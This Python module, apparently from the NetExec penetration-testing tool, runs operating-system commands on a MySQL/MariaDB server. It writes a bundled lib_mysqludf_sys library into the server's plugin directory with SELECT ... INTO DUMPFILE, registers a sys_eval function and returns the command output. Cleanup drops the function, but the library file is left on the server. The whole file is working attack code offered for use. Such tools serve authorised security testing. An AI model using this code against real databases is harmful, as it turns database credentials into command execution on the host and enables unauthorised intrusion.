import os

from pymysql.err import OperationalError

from nxc.paths import DATA_PATH

UDF_DATA_DIR = os.path.join(DATA_PATH, "mysql_udf")
ER_FILE_EXISTS = 1086  # https://dev.mysql.com/doc/mysql-errors/8.4/en/server-error-reference.html#error_er_file_exists


def oneline(e):
    """Flatten a (possibly multi-line) exception message onto a single line"""
    return " - ".join(str(e).splitlines())


class MySQLEXEC:
    """Run OS commands on a MySQL/MariaDB server through a lib_mysqludf_sys sys_eval() UDF.

    Reference: https://github.com/mysqludf/lib_mysqludf_sys
    """

    def __init__(self, connection, logger, udf_path=None):
        self.conn = connection
        self.logger = logger
        self.udf_path = udf_path
        self.function_created = False
        self.library_path = None

    def scalar(self, query, args=None):
        with self.conn.cursor() as cur:
            cur.execute(query, args)
            row = cur.fetchone()
        return row[0] if row else None

    def show_variable(self, name):
        with self.conn.cursor() as cur:
            cur.execute("SHOW VARIABLES LIKE %s", (name,))
            row = cur.fetchone()
        return row[1] if row else None

    def select_library(self):
        """Pick the bundled library name from the server OS and machine architecture."""
        os_name = (self.scalar("SELECT @@version_compile_os") or "").lower()
        machine = (self.scalar("SELECT @@version_compile_machine") or "").lower()
        is_windows = "win" in os_name
        is_64 = any(tag in machine for tag in ("64", "amd64", "aarch64", "arm64"))
        return f"lib_mysqludf_sys_{'64' if is_64 else '32'}.{'dll' if is_windows else 'so'}"

    def execute(self, command):
        library_name = self.select_library()
        source = self.udf_path or os.path.join(UDF_DATA_DIR, library_name)
        if not os.path.isfile(source):
            self.logger.fail(f"UDF library not found: {source}, supply one with --udf-path")
            return None

        plugin_dir = self.show_variable("plugin_dir")
        if not plugin_dir:
            self.logger.fail("Could not read plugin_dir, cannot deploy the UDF library")
            return None

        secure_file_priv = self.show_variable("secure_file_priv")
        self.logger.debug(f"plugin_dir={plugin_dir} secure_file_priv={secure_file_priv}")

        soname = os.path.basename(source)
        separator = "\\" if "\\" in plugin_dir else "/"
        target = plugin_dir.rstrip("/\\") + separator + soname

        with open(source, "rb") as f:
            data = f.read()

        try:
            with self.conn.cursor() as cur:
                # INTO DUMPFILE takes a literal path, so it is escaped into the statement rather than bound
                try:
                    cur.execute(f"SELECT UNHEX(%s) INTO DUMPFILE {self.conn.escape(target)}", (data.hex(),))
                except OperationalError as e:
                    # INTO DUMPFILE never overwrites, so a library left in plugin_dir by a previous run is reused rather than treated as a failure
                    if not (e.args and e.args[0] == ER_FILE_EXISTS):
                        raise
                    self.logger.debug(f"UDF library already present at {target}, reusing it")
                self.library_path = target
                cur.execute("DROP FUNCTION IF EXISTS sys_eval")
                cur.execute(f"CREATE FUNCTION sys_eval RETURNS STRING SONAME {self.conn.escape(soname)}")
                self.function_created = True
                cur.execute("SELECT sys_eval(%s)", (command,))
                row = cur.fetchone()
            output = row[0] if row and row[0] is not None else ""
            return output.decode(errors="replace") if isinstance(output, bytes) else output
        except Exception as e:
            self.logger.fail(f"UDF command execution failed: {oneline(e)}")
            return None
        finally:
            self.cleanup()

    def cleanup(self):
        if self.function_created:
            try:
                with self.conn.cursor() as cur:
                    cur.execute("DROP FUNCTION IF EXISTS sys_eval")
            except Exception as e:
                self.logger.debug(f"Failed to drop sys_eval: {oneline(e)}")
        if self.library_path:
            self.logger.debug(f"UDF library left at {self.library_path}, it cannot be removed over SQL")
